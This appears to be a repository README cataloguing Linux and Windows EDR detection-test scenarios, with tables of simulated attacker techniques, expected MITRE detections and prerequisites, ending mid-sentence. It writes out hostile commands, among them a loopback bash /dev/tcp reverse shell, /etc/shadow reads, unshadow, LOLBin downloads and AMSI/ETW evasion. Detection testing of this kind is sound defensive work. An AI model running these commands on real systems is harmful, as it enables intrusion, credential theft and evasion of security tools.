# Scenario catalog

Each scenario is one script that performs one technique, benign by construction. Linux scenarios
come with a `<name>.yaml` sidecar listing the detections they must trigger; the script's header
comment explains the technique, the detection logic it exercises and how to read the result.

Run them only on a disposable test machine. See the [repository README](../README.md) for how to
run a scenario and what its exit code means.

Source paths in the header comments (`crates/rules/src/state.rs`, `apps/agent/src/...`) are
relative to the [agent](https://github.com/synthaea-lab/agent) repository. Usage lines that start
the agent (`target/release/agent run`) run in an agent checkout; the scenario itself runs from the
root of this repository.

## Layout

Each scenario lives in a per-platform folder chosen by its sidecar's `platform:` field:
`scenarios/linux/<name>.{sh,yaml}` for Linux, `scenarios/windows/<name>.{ps1,yaml}` for Windows.
A scenario's script, its sidecar and the helpers it needs (a YARA rule, a compiled stimulus) sit
together in that folder. The shared PowerShell helpers are in `scenarios/windows/common.ps1`; the
shared shell helpers are in `lib/common.sh` at the repository root, which each Linux script sources
through `../../lib/common.sh`. The sidecar-hash manifest `scenarios/sidecars.sha256` stays at the
`scenarios/` root.

## Linux

Unless noted, a scenario runs as an ordinary user against an agent started with
`agent run --standalone`.

### Process and command line

| Scenario | Simulates | Expected detection | Needs |
| --- | --- | --- | --- |
| `lineage.sh` | A process named like a web server spawns a shell | `T1059` | |
| `lineage-thread-exec.sh` | The same, but the shell is exec'd by a second thread of the web server's child | `T1059` | `cc` |
| `argv.sh` | A shell one-liner with a base64 decode in its arguments | `T1059.004` | |
| `argv-padding.sh` | A `sh -c` script whose command sits in the middle of 3 KiB of no-op padding, the part the probe does not capture | `T1027.010` | |
| `encoded-stager.sh` | A base64 blob in a file, decoded with `base64 --decode` and piped into `sh` | `T1059.004` | |
| `ld-preload-hijack.sh` | `LD_PRELOAD` pointed at a shared object outside the dynamic linker's trusted paths | `T1574.006` | A C compiler (`cc`) |
| `ld-audit-hijack.sh` | `LD_AUDIT` pointing at a benign rtld-audit library under `/tmp` | `T1574.006` | `cc`, glibc for the library to load |
| `ld-preload-evasion.sh` | Seven ways to load a library from `/tmp` while the `LD_PRELOAD`/`LD_AUDIT`/`LD_LIBRARY_PATH` value looks trusted: relative path, `..`, space list, bare name, `LD_AUDIT` next to a trusted `LD_PRELOAD`, a repeated name, a value cut at the sensor's slot | `T1574.006` ×7 | `cc` |
| `pid-reuse.sh` | A recycled pid posing as `sed` renames files; `real` mode runs a real `sed -i.bak` as a control | `T1486` (`recycled`), none (`real`) | root, `python3` |

### Network

| Scenario | Simulates | Expected detection | Needs |
| --- | --- | --- | --- |
| `beacon.sh` | Periodic connections to the same local destination | `T1071/T1041`, `T1571` (its own listener) | `nc` |
| `respawn-beacon.sh` | A beacon that respawns after each connection | `T1071/T1041`, `T1571` (its own listener) | `nc` |
| `network-scan.sh` | A pure-bash `/dev/tcp` scanner in the scenario's own shell: 30 loopback addresses on one port, then 30 closed ports on the machine's own address | `T1046/T1210` (SCAN-SPREAD), `T1046` (SCAN-VERTICAL) | `ip`, an IPv4 default route |
| `nmap-scan.sh` | An `nmap -sT` scan of ports 1-1024 of the machine's own address, then a `-sV` banner probe of a loopback listener: the tool counterpart of `network-scan.sh` | `T1046` (SCAN-VERTICAL), `T1571` (its own listener), `T1071.004` (nmap's probe of port 853) | `nmap`, `nc`, `ip` |
| `dropper-chain.sh` | One process downloads, writes and executes a payload | `T1105/T1059/T1071` | `nc`, `curl` |
| `browser-scratch-lookalike.sh` | `curl` writes a file named like a browser's own scratch file (`/tmp/.org.chromium.Chromium.XXXXXX`): the boundary of the correlator's browser exemption, pair of `benign-browser-headless` | `T1105/T1059/T1071`, `T1105`, `T1571` | `nc`, `curl` |
| `download-exec.sh` | `curl` downloads a script from a loopback server, then a second process runs it | `T1105`, `T1105/T1059/T1071`, `T1059/T1071` | `curl`, `python3`, `cmp` |
| `bind-shell.sh` | A shell served on a loopback port through a listening `nc` | `T1571`, `T1059/T1071` | `nc` |
| `dns-exfil.sh` | Data chunked into high-entropy DNS subdomains of a domain that never resolves | `T1048.003/T1071.004` | `python3`, glibc, agent flag `--enable-dns-capture` |

### Persistence and defense evasion

| Scenario | Simulates | Expected detection | Needs |
| --- | --- | --- | --- |
| `persistence-write.sh` | A marked comment line appended to `~/.bashrc`, removed on exit | `T1546.004` | |
| `profile-d-write.sh` | A never-sourced `*.marker` file written under `/etc/profile.d/`, removed on exit | `T1546.004` | root |
| `persistence-paths.sh` | One write-intent open in each of eighteen other persistence locations (ld.so, PAM, systemd units and generators, login files, udev, XDG autostart, rc.local, init.d, sudoers.d): empty `*.marker` files and empty appends, undone on exit | `T1574.006` ×2, `T1556.003` ×2, `T1543.002` ×4, `T1546.004` ×5, `T1546.017`, `T1547.013`, `T1037.004`, `T1037`, `T1548.003` | root |
| `cron-d-write.sh` | A `*.marker` file holding one comment line written under `/etc/cron.d/`, removed on exit | `T1053.003` | root |
| `cron-bypass.sh` | Five other ways to schedule a cron job, each a comment-only file or line undone on exit: `mv` into `/etc/cron.d/`, an `/etc/crontab` append, an `/etc/cron.daily/` file, `crontab -u nobody -`, a relative write after `cd /etc/cron.d` | `T1053.003` ×6, `T1007` ×2 (its `crontab -l` checks) | root |
| `cron-relative-cd.sh` | A `*.marker` comment file written under `/etc/cron.d/` by a relative path, the shell leaving the directory right after; removed on exit | `T1053.003` | root |
| `at-job.sh` | A no-op job queued with `at` for one hour from now, then removed with `atrm` before it runs (Debian's queue, `/var/spool/cron/atjobs/`, or RHEL's, `/var/spool/at/`) | `T1053.002` | `at` |
| `anacrontab-write.sh` | A comment line appended to `/etc/anacrontab`, anacron's table, then the table restored byte for byte | `T1053.003` ×2 (the append and the restore) | root, `anacron` |
| `apt-hook-persistence.sh` | A comment-only `*.disabled` file in `/etc/apt/apt.conf.d/`, then two `apt-get update` runs (empty source list, lists in a work directory, no network) whose `APT::Update::Pre-Invoke` hook, from an `APT_CONFIG` file and from `-o`, copies a comment-only marker into `/etc/cron.d/`; all removed on exit | `T1546.016`, `T1053.003` ×2 (one per hook), `T1059.004` (Sigma, the `-o` hook) | root, `apt-get` |
| `system-binary-replaced.sh` | Its own copy of `true` planted in `/usr/bin` and overwritten in place, then a staged copy renamed from `/var/tmp` into `/usr/sbin`; no binary the system ships is touched, both removed on exit | `T1554` ×3 | root |
| `ssh-authorized-keys.sh` | A comment line (no key) appended to the user's `~/.ssh/authorized_keys`, truncated away on exit | `T1098.004` | an existing `~/.ssh/authorized_keys` |
| `log-clear.sh` | A throwaway file under `/var/log/` deleted | `T1070.002` | root |
| `journald-vacuum.sh` | `journalctl --vacuum-time=1s` run against a throwaway journal directory | `T1070.002` | `journalctl` (systemd) |
| `history-file-delete.sh` | `rm` of a throwaway `.bash_history` in a work directory | `T1070.003` (Sigma) | |
| `history-logging-disabled.sh` | `bash -c` with `unset HISTFILE`, `sh -c` with `HISTFILE=/dev/null`, and a throwaway `.bash_history` symlinked to `/dev/null` with `ln`, then a `bash -c` that only resizes its history, which must stay quiet | `T1562.003` ×3 (Sigma) | |
| `touch-timestomp-service.sh` | `touch -r` onto a throwaway `*.service` file in a work directory | `T1070.006` (two alerts: Sigma, the new file times) | `bpf` in the active LSM list |
| `firewall-flush.sh` | `iptables -F` inside a throwaway network namespace; the host's rules are untouched | `T1562.004` (Sigma) | opt-in: root, `iptables` (not on every box), `unshare` |
| `shell-pipe-to-shell.sh` | A harmless `bash -c` one-liner piped into `sh` | `T1059.004` (Sigma) | |
| `reverse-shell.sh` | The textbook `bash -i >& /dev/tcp/127.0.0.1/PORT 0>&1` reverse shell, answering `id` and `exit` for a loopback listener on the same host | `T1059.004/T1071` (Sigma, two alerts: `setsid` and the bash it starts), `T1571` (the listener) | `nc`, `setsid` |
| `sigma-persistence-tmp-exec.sh` | Four persistence command lines (`crontab -e` with a no-op editor, two no-op appends in a throwaway HOME, a stand-in `systemctl enable`) and a binary run from each of `/tmp`, `/var/tmp`, `/dev/shm`, a `Downloads` and a `.cache` directory | `T1053.003/T1098.004/T1543.002` (Sigma `persistence`), `T1059/T1036` (Sigma `susp_tmp_exec`), `T1098.004` and `T1546.004` (the two appends, file-write rule) | `crontab` |
| `gtfobins-shells.sh` | The shell escape of apt (rpm on an RPM-family host), awk, capsh, env, find, flock, gcc, nice, rsync, ssh and vim, each shell doing nothing | `T1059.004` ×12, `T1059.004/T1548` ×2 (Sigma) | `capsh`, `dash`, `gcc`, `rsync`, `ssh`, `vim`, `apt-get` or `rpm` |
| `shadow-file-copy.sh` | `cp --attributes-only /etc/shadow` into a work directory: the copy takes the mode and owner and none of the data | `T1003.008` (Sigma, and the credential-read rule on the open) | root |
| `setcap-shell-uid.sh` | `setcap cap_setuid+ep` on a copy of `/bin/true` named `bash`, in a work directory | `T1548` (Sigma) | opt-in: root, `setcap` (libcap2-bin, not on every box) |
| `sudo-vim-shell-escape.sh` | `sudo vim` with a shell escape that runs `true` | `T1548.003`, with `T1059.004` and `T1059.004/T1548` from the GTFOBins rules (Sigma) | `sudo` without a password, `vim` |
| `curl-upload-cloud-storage.sh` | `curl --upload-file` of a throwaway file to a storage service name that resolves to loopback; nothing leaves the machine | `T1567.002` (Sigma) | `curl` |
| `curl-upload-paste-service.sh` | `curl --data-binary @file` to a paste service name that resolves to loopback; nothing leaves the machine | `T1567.003` (Sigma) | `curl` |
| `sigma-audit-cred-archive.sh` | Four command lines through stand-ins (copies of `/bin/true` named after the tool): `auditctl -e 0`, `systemctl mask --now auditd`, `unshadow /etc/passwd /etc/shadow`, a passworded `7z` of an SSH key | `T1562.001` x3 (two Sigma rules and the agent's security-tool-stop rule), `T1003.008`, `T1560.001` (Sigma) | |
| `sigma-chmod-account.sh` | `chmod +x` on a file under /tmp, then the local accounts read with `getent passwd` and `cat /etc/passwd`, all for real | `T1222.002` ×1, `T1087.001` ×2 (Sigma) | |
| `sigma-chmod-dracut-lookalike.sh` | `chmod 755` on a directory under `/var/tmp/dracut.<id>/`, dracut's staging path, run by a script that is not dracut: the boundary of the dracut filter in chmod_sensitive_dirs (pair of `benign-initramfs-build`) | `T1222.002` ×1 (Sigma) | |
| `base64-pipe-shell.sh` | `bash -c` one-liner that decodes a harmless base64 text into `sh` | `T1059.004/T1027`, with three `T1059.004` (`shell_pipe_to_shell` and the agent's base64-decode rule twice) | `base64` |
| `browser-spawned-shell.sh` | A copy of the shell named `firefox` starts `sh -c true` | `T1189/T1059.004` (Sigma) | |
| `sigma-evasion-impact.sh` | Twelve defense evasion and impact command lines (syslog removed, `chattr -i`, UFW, firewalld and Kaspersky stopped, sleep targets masked, hidepid, miner arguments, an offensive tool, `usermod -aG root`, `bpftrace --unsafe`, `auditctl -D`), each run by a copy of `/bin/true` named after the tool | `T1562.001` ×2, ten other techniques ×1 (Sigma) | |
| `sigma-exec-cred-c2.sh` | Sixteen execution, credential access and C2 behaviours (Python one-liners, encoded shebang, download to /tmp, nohup, shell under java, TruffleHog under node, .htpasswd search, history read, exploit clone, SSM re-registration, GobRAT grep, Triple Cross), harmless ones for real and the others as stand-ins | `T1059.006`, `T1552.001`, `T1014`, `T1036.005` ×2 each, ten other techniques ×1 (Sigma, and the agent's masquerading rule) | `python3`, `curl`, `git` |
| `sigma-low-discovery.sh` | Twelve low-severity discovery, collection and access command lines (getcap -r, xclip -o, crontab -l, dd from /dev/zero, grep for an architecture or an EDR name, getent group, ping to a private address, chown root + chmod u+s, the /proc and /.dockerenv container checks, a TeamViewer session), xclip and TeamViewer as stand-ins | `T1082` ×3, `T1069.001` ×2, eight other techniques ×1 (Sigma) | `getcap` |
| `sigma-parent-cmdline.sh` | Four parents told by their command line: whoami under a JVM stand-in whose arguments say Tomcat, a shell under `python3 ... celery worker`, the `git -p help` pager escape on a git stand-in, whoami under `bash -i` | `T1505.003`, `T1059.004`, `T1059.004/T1036`, `T1059` ×1 each (Sigma `ParentCommandLine`) | `python3`, `bash` |
| `kernel-module-load.sh` | The distribution's `dummy` module copied under `/tmp` and loaded from there with `insmod` (no interface created), then unloaded | `T1547.006` | root, `insmod` (kmod), a `dummy` module not loaded |
| `ptrace-inject.sh` | A Python process attaches to a `sleep` it did not start, writes one word of its memory back unchanged, detaches | `T1055.008` | root, `python3` |
| `process-vm-write-inject.sh` | A Python process reads 8 bytes of a `sleep` it did not start and writes them back with `process_vm_writev(2)`, no ptrace attach | `T1055` | root, `python3` |
| `proc-mem-inject.sh` | A Python process opens the `/proc/<pid>/mem` of a `sleep` it did not start read-write and writes 8 bytes back unchanged, no ptrace call | `T1055.009` | root, `python3` |
| `systemd-unit-start.sh` | A oneshot unit written under `/etc/systemd/system/` and started, then a long-installed distribution unit started, which must stay silent | `T1543.002` (two alerts: the file, the start) | root, `systemctl` |
| `systemd-timer.sh` | `/bin/true` scheduled one hour out with `systemd-run --on-active`, then a `.timer`/`.service` pair installed under `/etc/systemd/system/` and its timer started; both stopped and removed before they fire | `T1053.006` ×4, `T1543.002` | root, `systemd-run` |
| `kernel-thread-name.sh` | A copy of `/bin/sleep` started as `[kworker/0:2]` with `exec -a` and a copy of `/bin/true` named `kworker`, from a work directory under `$HOME`, then `/usr/bin/[` run as the test program, which must stay quiet | `T1036.004` ×2 (Sigma) | |
| `space-after-filename.sh` | A copy of `/bin/true` named `report.txt ` (trailing space) run from a work directory under `$HOME`, removed on exit | `T1036.006` | |
| `shell-trap-payload.sh` | `sh -c` and `bash -c` planting a trap (on exit as signal `0`, on `TERM`) whose action starts a marker script with `nohup`, from a work directory under `$HOME` | `T1546.005` ×2 (Sigma) | |
| `upx-packed-exec.sh` | A copy of `/bin/true` packed with `upx` in a work directory under `$HOME` and run, then a plain copy of the `upx` tool itself, which must stay quiet | `YARA` (`upx_packed_elf`, T1027.002), `RESPONSE-QUARANTINE`, `T1070.006` | `upx` |
| `compile-after-delivery.sh` | A harmless C source dropped directly in `/tmp` and one under a dot-named directory there, compiled with `cc` into a work directory under `$HOME` and run | `T1027.004` ×2 (Sigma) | |
| `privileged-container-run.sh` | `docker run --privileged`, `podman run --pid=host` and `nerdctl run -v /:/host` through stand-ins of `/bin/true`, then a `docker run` mounting a host subdirectory only, which must stay quiet | `T1610` ×3 (Sigma) | |
| `timestomp-linux.sh` | File times set explicitly three ways, next to a write, a plain `touch` and a `chmod` that must stay silent | `T1070.006` (three alerts) | `bpf` in the active LSM list, kernel 5.14 or later (an agent with agent#443 below 6.3) |
| `signal.sh` | Unprivileged `SIGTERM` and `SIGKILL` aimed at the agent, amid unrelated signal traffic | `T1562.001` | root; the `kill` and `verify-kill` modes restart the agent |
| `selinux-permissive.sh` | `setenforce 0` on an enforcing SELinux host, restored on exit | `T1562.001/T1562.004` | root, `setenforce`, SELinux enforcing |
| `account-add-backdoor.sh` | A locked `nologin` account (`synthaea-scn-NNNNN`) created with `useradd`, added to `wheel` (or `sudo`) with `usermod`, deleted on exit. **Gap**: no `T1136.001` yet, only `T1070.006` on `/etc/passwd-` | none yet (`T1136.001` expected) | root, `useradd`, `usermod`, `userdel` |

### Fileless execution and credential-access evasion

Scenarios that exercise an evasion mechanism before a benign, marked action. `openat2-open.sh`
and `procfs-alias-read.sh` reach a watched credential file through what were sensor blind spots
(agent#349, closed by agent#445; agent#357, closed by agent#469). Both now raise their detection
and run in the rig's gated default set. `proc-name-spoof.sh` reads the same file through plain
`openat(2)` and is their positive control.

| Scenario | Simulates | Expected detection | Needs |
| --- | --- | --- | --- |
| `memfd-exec.sh` | A benign ELF (`/bin/true`) copied into a `memfd_create(2)` anonymous file and executed from `/proc/self/fd/<n>`, never touching disk | `T1620` | `python3` |
| `proc-name-spoof.sh` | A process renamed to `sshd` with `prctl(PR_SET_NAME)` then reading `/etc/shadow` through `openat(2)`; the masquerade must not evade the credential-read rule | `T1003.008` | root, `python3` |
| `openat2-open.sh` | `/etc/shadow` opened through the unhooked `openat2(2)` syscall instead of `openat(2)` | `T1003.008` | root, `python3`, kernel 5.6 or later |
| `procfs-alias-read.sh` | `/etc/shadow` read through the `/proc/self/root/` alias, which the file sensor's path filter dropped until agent#469 | `T1003.008` | root, `python3` |

### Discovery, collection and impact

Each proves an agent rule that had no scenario before. The first four cross a rule's threshold
(distinct commands, services or files from one lineage or process) once; the last three found
gaps the sensor's path filter hid (agent#481, agent#484) or no rule covered (rules#19).

| Scenario | Simulates | Expected detection | Needs |
| --- | --- | --- | --- |
| `recon-burst.sh` | Nine discovery commands from one shell, across processes, system, network and accounts | `T1057/T1082/T1016/T1087` (RECON-BURST) | `ip`, `ss` |
| `ssh-private-key-read.sh` | A copy of `cat` dropped under `/tmp` reads a throwaway `~/.ssh/id_ecdsa_sk`; refuses to run if that key exists | `T1552.004` (CREDENTIAL-READ), `T1059/T1036` (`susp_tmp_exec`) | |
| `browser-store-read.sh` | A copy of `cat` run from `/tmp` reading a throwaway Firefox `cookies.sqlite` and Chrome `Login Data`, each in a throwaway profile directory | `T1539`, `T1555.003`, `T1059/T1036` |  |
| `staging-dir.sh` | One `python3` process copies 120 throwaway documents from 12 folders of the home directory into one directory under `/tmp` | `T1074.001` (STAGING-DIR) | `python3` |
| `service-stop-burst.sh` | Five `systemctl --user stop`, one per service, on units that do not exist | `T1489` (SERVICE-STOP-BURST) | `systemctl` |
| `proc-mem-read.sh` | A `python3` process searches a sibling `sleep`'s stack for a secret through `/proc/<pid>/mem`, read-only, the way mimipenguin scrapes a password | `T1003.007` | root, `python3` |
| `input-device-read.sh` | A keylogger's first step: the keyboard's `/dev/input/event<N>` opened read-only and closed, nothing read | `T1056.001` (INPUT-DEVICE-READ) | root, `python3`, a keyboard input device |
| `sigma-network-sniffing.sh` | `tcpdump -i` and `ngrep -d` command lines through stand-in copies of `/bin/true` | `T1040` ×2 (`network_sniffing`) | |
| `sigma-collection-tunnel.sh` | After the foothold: `cat /etc/login.defs`, screen, microphone and webcam captures and a `chisel` and `ssh -N -R` tunnel through stand-ins of `/bin/true`, then `shred -u` of a throwaway file | `T1201`, `T1113`, `T1123`, `T1125`, `T1572/T1090`, `T1572`, `T1070.004` | `shred` |
| `sigma-timer-hidden-lock.sh` | A payload scheduled with `systemd-run --on-calendar`, run from a dot-named directory under `/tmp`, then `passwd -l`, `usermod -L` and `chage -E 0` on an administrator, all through stand-ins of `/bin/true` | `T1053.006`, `T1564.001`, `T1059/T1036`, `T1531` ×3 |  |
| `sigma-log-stop-container-exec.sh` | `systemctl stop rsyslog` and `systemctl mask systemd-journald`, then `kubectl exec … -- /bin/sh` and `docker exec … bash`, all through stand-ins of `/bin/true` | `T1562.006` ×2, `T1609` ×2 |  |

### Ransomware and response

| Scenario | Simulates | Expected detection | Needs |
| --- | --- | --- | --- |
| `ransomware-rename-burst.sh` | A burst of renames, each appending a suffix to the original name | `T1486` | `python3` |
| `ransomware-reflex.sh` | A benign encryptor reads planted canaries, then renames files one by one | `T1083`, `T1486`, `RESPONSE-KILL` | `python3`; `[deception] canary_dirs` in `agent.toml` and `CANARY_DIR` set to it; `EXPECT=enforce` or `EXPECT=observe` |
| `response.sh` | A process beacons every second while a YARA-marked payload is written | `BAYES`, `RESPONSE-KILL`, `RESPONSE-QUARANTINE` | `nc`; `response-marker.yar` installed under `<content-dir>/rules/yara/`; `EXPECT=enforce` or `EXPECT=observe` |

`EXPECT` states how the agent was started: `enforce` with `--enable-kill` (and
`--enable-quarantine` for `response.sh`), `observe` without them. The scenario checks its own
side: in `enforce` mode the process was killed, in `observe` mode it ran to completion.

### Log sources

These need a real service and a `[[logs.sources]]` entry in `agent.toml`; the script header shows
the configuration.

| Scenario | Simulates | Expected detection | Needs |
| --- | --- | --- | --- |
| `mysql-failed-login.sh` | Six failed logins against a local MariaDB or MySQL server | `T1110` | MariaDB or MySQL logging to a file; a `mysql_error` source |
| `web-webshell.sh` | One request per web-attack signature, then a shell spawned by a process named `nginx` | `T1505.003`, `T1059` | nginx or Apache on port 80, `curl`; an `access_combined` source |
| `web-webshell-php.sh` | A real PHP web shell dropped under the web root and run through a request | `T1505.003`, `T1059` | root, Apache with PHP-FPM on port 80, `curl`; an `access_combined` source |
| `web-custom-logformat.sh` | Requests to an Apache vhost whose log is not in combined format | `LOG-SOURCE` | Apache vhost with a custom `LogFormat` on port 8081, `curl`; declared as `access_combined` |

### Fleet

| Scenario | Simulates | Expected detection | Needs |
| --- | --- | --- | --- |
| `prevalence-lineage.sh` | The `lineage.sh` chain from a directory named by `TAG`, run on two hosts | `T1059`, `T1059/T1036`, `T1505.003`, with the case showing how many hosts saw the transition | Two hosts with agents uploading to a [control plane](https://github.com/synthaea-lab/server) (not `--standalone`); `TAG` set |

### Benign corpus (no detection expected)

The inverse of the attack scenarios: ordinary, harmless admin and developer activity that must
raise **nothing**. Each has an empty `expected_detections`, so any alert the agent raises is a
false-positive finding, reported as `unexpected` by the [rig](https://github.com/synthaea-lab/rig)
runner (`set=benign`, run only by name, never in the gated default set). They feed the
no-false-kills calibration corpus (roadmap §2). Each exercises a real workload and cleans up
after itself.

| Scenario | Simulates | Expected detection | Needs |
| --- | --- | --- | --- |
| `benign-apt-update.sh` | `apt-get update`: an ordinary package-metadata refresh | None (benign) | root, `apt-get` |
| `benign-apt-install.sh` | A tiny package (GNU `hello`) installed, run once and purged | None (benign) | root, `apt-get`, `dpkg` |
| `benign-initramfs-build.sh` | An initramfs built with `mkinitramfs -o` (Debian) or `dracut --force` (RHEL, Fedora) into a work directory (not `/boot`): one `cp -p` per kernel module, units and udev rules copied into a staging tree | None (benign) | root, `mkinitramfs` or `dracut` |
| `benign-timesyncd-clock.sh` | Waits for a synchronized `systemd-timesyncd` to save its clock file (`/var/lib/systemd/timesync/clock`, an explicit mtime every `SaveIntervalSec`); changes nothing on the host | None (benign) | root, a running and synchronized `systemd-timesyncd` |
| `benign-dnf-update.sh` | `dnf makecache --refresh`: an ordinary package-metadata refresh, the `benign-apt-update` analogue for RPM systems | None (benign) | root, `dnf` |
| `benign-dnf-install.sh` | A tiny package (`tree`) installed, run once and removed, the `benign-apt-install` analogue for RPM systems | None (benign) | root, `dnf`, `rpm` |
| `benign-build.sh` | A hello-world C program cloned from a local git repo and built and run with `make`/`cc` | None (benign) | `git`, `make`, `cc` |
| `benign-systemd-timer.sh` | A long-installed distribution oneshot (`apt-daily.service`, else `systemd-tmpfiles-clean.service`) started as its timer would | None (benign) | root, `systemctl` |
| `benign-pip-install.sh` | A pure-Python wheel (`six`) installed into a `venv` under `$HOME` with `pip`, then uninstalled | None (benign) | `python3` (and `python3-venv`), network |
| `benign-npm-install.sh` | A dependency-free package (`isarray`) installed into a throwaway project with `npm` | None (benign) | `npm`, network |
| `benign-git-build.sh` | A multi-file C program cloned from a local git repo and built and run with `make`/`cc` | None (benign) | `git`, `make`, `cc` |
| `benign-curl-download.sh` | A benign static file fetched over HTTPS to a throwaway path (never executed) with `curl`/`wget` | None (benign) | `curl` or `wget`, network |
| `benign-browser-headless.sh` | A `chromium`/`chrome` binary rendering a local `file://` page with `--headless --dump-dom` | None (benign) | `chromium`/`chromium-browser`/`google-chrome` |
| `benign-logrotate-force.sh` | `logrotate --force` three times on a log and a state file under `$HOME`: rename, create, gzip | None (benign) | `logrotate`, `gzip` |
| `benign-ssh-keygen-home.sh` | An ed25519 key pair generated under `~/.ssh` with `ssh-keygen`, fingerprint and public key read back, deleted | None (benign) | `ssh-keygen` |
| `benign-selinux-diagnostics.sh` | `sestatus`, `getsebool -a`, `ls -Z`, `restorecon`, `semanage fcontext -l` and `ausearch -m avc` as root | None (benign) | root, SELinux, `semanage`, `ausearch` |
| `benign-sudo-command.sh` | `sudo -n true`, `sudo -n -l` and `sudo -n id` as an administrator would (on a systemd-userdb host each can make `systemd-userwork` read `/etc/shadow`) | None (benign) | `sudo` with no password |

## Windows

The Windows scenarios run on a stock Windows PowerShell 5.1, under any locale. Each has a
sidecar except `windows-container`, and each script's header states what must fire.

| Scenario | Simulates | Expected detection | Needs |
| --- | --- | --- | --- |
| `encoded-powershell.ps1` | `powershell.exe -EncodedCommand` with a benign payload | `T1059.001` | |
| `scheduled-task-persistence.ps1` | `schtasks.exe /Create` of a demo task that never runs, then deleted | `T1053.005` | Administrator |
| `service-install-persistence.ps1` | `sc.exe create` of a demo service that never starts, then deleted | `T1543.003` | Administrator |
| `create-account-persistence.ps1` | `net user /add` of a local account outside any privileged group, then deleted | `T1136.001` | Administrator |
| `bits-job.ps1` | `bitsadmin /transfer` of a `whoami.exe` copy from a local listener, then run | `T1197`, `T1059/T1036` (Sigma: the payload starts from `%TEMP%`) | Self-checking by hand with `-AgentExe`, which needs Administrator |
| `windows-container.ps1` | Processes in a process-isolated container and on the host | No alert: container attribution on the container's processes only | Administrator; the Containers feature and Docker in Windows-containers mode (Windows Server 2025, or Windows 11 22H2 or later Pro or Enterprise); self-checking with `-AgentExe` |
| `amsi-bypass.ps1` | A `powershell.exe -Command` that names AMSI internals so AMSI scans them; the scanner is not disabled | `T1562.001` | AMSI ETW provider captured |
| `etw-patch.ps1` | This PowerShell silences its own managed ETW provider (process-local), then runs an encoded command | `T1059.001`, `T1059.001/T1027` | |
| `powershell-v2-downgrade.ps1` | Three `powershell.exe -version 2 -EncodedCommand` invocations | `T1059.001`, `T1059.001/T1027`, `T1059` | |
| `defender-exclusion-add.ps1` | A Defender path exclusion added with `Set-MpPreference`, then removed | `T1562.001` | Administrator; Defender active |
| `ppid-spoof.ps1` | A benign child created with a spoofed parent (`PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`) | `T1134.004` (**gap**: not raised yet, agent#32) | Administrator |
| `remote-thread-inject.ps1` | `CreateRemoteThread` into a marked `ping.exe` at `kernel32!Sleep(0)`; nothing is written into the target | `T1055` | Administrator, 64-bit PowerShell |
| `ads-hide.ps1` | `cmd /c type payload.txt > invoice.txt:evil` on a decoy file, plus a `:Zone.Identifier` that must stay quiet | `T1564.004` | Administrator |
| `self-spawn-masquerade.ps1` | A copy of `hostname.exe` named `msedge.exe` in `%TEMP%`, started three times: a browser's name at the wrong place must not inherit the browser exclusion | `T1059` (self-spawn), `T1059/T1036` ×3 (Sigma) | |
| `sigma-lolbins.ps1` | `nltest /domain_trusts`, `certutil -urlcache`, `mshta`, `regsvr32 /s \\host\share`, `rundll32 shell32.dll,ShellExec_RunDLL` aimed at nothing that answers, and `wevtutil cl` of a log of its own | `T1482`, `T1105`, `T1218.005`, `T1218.010`, `T1218.011` (Sigma), `T1070.001` ×4 | Administrator |
| `registry-run-key.ps1` | `reg.exe add` under `HKCU\...\Run` and `HKLM\...\RunOnce`, `New-ItemProperty` under `HKCU\...\Run`, each deleted seconds later, and a near miss under a key of its own | `T1547.001` ×3 | Administrator |
| `registry-winlogon-ifeo.ps1` | `reg.exe add` of the machine Winlogon `Userinit` with its own data, `New-ItemProperty` of a per-user Winlogon `Shell`, an IFEO `Debugger` and a `SilentProcessExit` `MonitorProcess` for a missing program, an IFEO `Debugger` on `sethc.exe`, each deleted seconds later, and two near misses | `T1547.004` ×2, `T1546.012` ×2, `T1546.008` ×1 | Administrator |
| `registry-autostart-locations.ps1` | BootExecute, the LSA package lists, AppInit_DLLs, a netsh helper rewritten with their own data; a screensaver, Active Setup `StubPath`, print port monitor and W32Time provider created under marked names and deleted; two quiet rewrites | `T1547.001`, `T1547.002`, `T1547.005`, `T1556.002`, `T1546.010` ×2, `T1546.007`, `T1546.002`, `T1547.014`, `T1547.010`, `T1547.003` | Administrator |
| `com-hijack.ps1` | A COM class registered in the user's own `HKCU\Software\Classes\CLSID` under marked CLSIDs: `InprocServer32` and `LocalServer32` pointing at absent files, a `TreatAs` redirection; deleted seconds later. The display name, `ThreadingModel` and an HKLM registration stay quiet | `T1546.015` ×3 | Administrator |
| `file-association-hijack.ps1` | A file type of its own registered in the user's own `HKCU\Software\Classes`: `shell\open\command` naming an absent program and a `shell\edit\command` `DelegateExecute`; deleted seconds later. The extension's mapping, `DefaultIcon` and an HKLM registration stay quiet | `T1546.001` ×2 | Administrator |
| `wmi-subscription.ps1` | A permanent WMI event subscription in `root\subscription`: an `__EventFilter` waiting for an event that cannot happen, a `CommandLineEventConsumer` naming an absent program and their binding, deleted seconds later. A temporary `Register-CimIndicationEvent` stays quiet | `T1546.003` | Administrator |
| `startup-folder.ps1` | A WScript.Shell shortcut in the user's Startup folder and a batch file in every user's, both naming an absent program, deleted seconds later. A shortcut in `Start Menu\Programs` stays quiet | `T1547.001` | Administrator |
| `taskbar-shortcut.ps1` | A shortcut of its own in the user's `Quick Launch\User Pinned\TaskBar`, written then rewritten with another target, and one directly in `Quick Launch`, naming absent programs; deleted seconds later. A Desktop and a Start Menu `Programs` shortcut stay quiet | `T1547.009` ×2 |  |
| `powershell-profile.ps1` | The user's `Microsoft.PowerShell_profile.ps1`, written then appended to, and every user's `$PSHOME\profile.ps1`, one comment line each, deleted seconds later. A `profile.ps1` in a module folder and another script next to the user's profile stay quiet | `T1546.013` ×2 | Administrator |
| `registry-logon-shim-print.ps1` | A logon script (`UserInitMprLogonScript`), a print processor, an installed shim database and a per-program shim of its own, naming absent files and deleted seconds later; the `Startup` and `Common Startup` folder locations rewritten with their own data. An `Environment` variable of its own and `Personal` stay quiet | `T1037.001`, `T1547.012`, `T1546.011`, `T1547.001` | Administrator |
| `service-registry-hijack.ps1` | A service's `ImagePath` (the Spooler's) and `Parameters\ServiceDll` (AxInstSV's) rewritten with their own data, and a `FailureCommand` of its own on the Spooler naming an absent file, deleted seconds later, all straight into the registry around the SCM. The Spooler's `DisplayName` and `Start` stay quiet | `T1574.011` | Administrator |
| `sigma-upload-group-add.ps1` | `bitsadmin /transfer /upload` to a closed local port, stopped and cancelled, and `Add-LocalGroupMember -SID S-1-5-32-544` of an account that does not exist | `T1041`, `T1098` (Sigma) | Administrator |

The five from `amsi-bypass` to `ppid-spoof` are EDR-evasion scenarios: each runs the real mechanism through a benign, marked,
